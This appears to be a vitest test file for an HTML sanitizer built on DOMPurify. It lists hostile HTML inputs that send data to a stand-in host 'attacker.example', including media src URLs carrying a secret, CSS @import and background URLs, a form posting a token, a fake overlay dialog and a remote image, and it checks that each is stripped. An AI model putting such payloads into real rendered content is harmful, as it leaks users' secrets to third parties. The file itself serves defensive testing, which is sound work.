import DOMPurify from 'dompurify';
import { describe, expect, it } from 'vitest';
import { sanitizeUntrustedHtml } from './sanitize-html';

const clean = (html: string): string => sanitizeUntrustedHtml(DOMPurify, html);
const parsed = (html: string): HTMLElement => new DOMParser().parseFromString(clean(html), 'text/html').body;

describe('sanitizeUntrustedHtml (S-108 Z6-3)', () => {
  it.each([
    '<video src="https://attacker.example/?d=SECRET"></video>',
    '<audio src="https://attacker.example/?d=SECRET"></audio>',
    '<video poster="https://attacker.example/p"><track src="https://attacker.example/t"></video>',
    'x<style>@import url(https://attacker.example/c.css)</style>',
    '<svg><style>@import url(https://attacker.example/s.css)</style></svg>',
    '<div style="background:url(https://attacker.example/bg)">a</div>',
    '<div style="position:fixed;inset:0">fake dialog</div>',
    '<table background="https://attacker.example/t"><tr><td>a</td></tr></table>',
    '<form action="https://attacker.example"><input name="token"><textarea></textarea><select><option>1</option></select></form>',
  ])('neutralises %s', (html) => {
    const out = clean(html);
    expect(out).not.toContain('attacker.example');
    expect(parsed(html).querySelector('video, audio, track, source, style, form, input, textarea, select, [style]')).toBeNull();
  });

  it('keeps ordinary markdown, links, classes and the copy button', () => {
    const body = parsed('<h2>T</h2><a href="https://x.dev">x</a><pre><code class="language-ts">a</code><button type="button" class="code-copy-btn"><svg viewBox="0 0 1 1"><path d="M0 0"/></svg></button></pre><table><tr><td align="right">1</td></tr></table>');
    expect(body.querySelector('a')?.getAttribute('href')).toBe('https://x.dev');
    expect(body.querySelector('button.code-copy-btn svg path')).not.toBeNull();
    expect(body.querySelector('code.language-ts')).not.toBeNull();
    expect(body.querySelector('td')?.getAttribute('align')).toBe('right');
  });

  it('keeps task list checkboxes as inert marks', () => {
    const body = parsed('<ul><li><input type="checkbox" disabled checked> done</li><li><input type="checkbox" disabled> todo</li></ul>');
    expect(Array.from(body.querySelectorAll('li')).map((li) => li.textContent)).toEqual(['☑ done', '☐ todo']);
  });

  it('still blocks remote images', () => {
    expect(clean('<img src="https://attacker.example/i.png">')).toContain('md-image-blocked');
  });
});
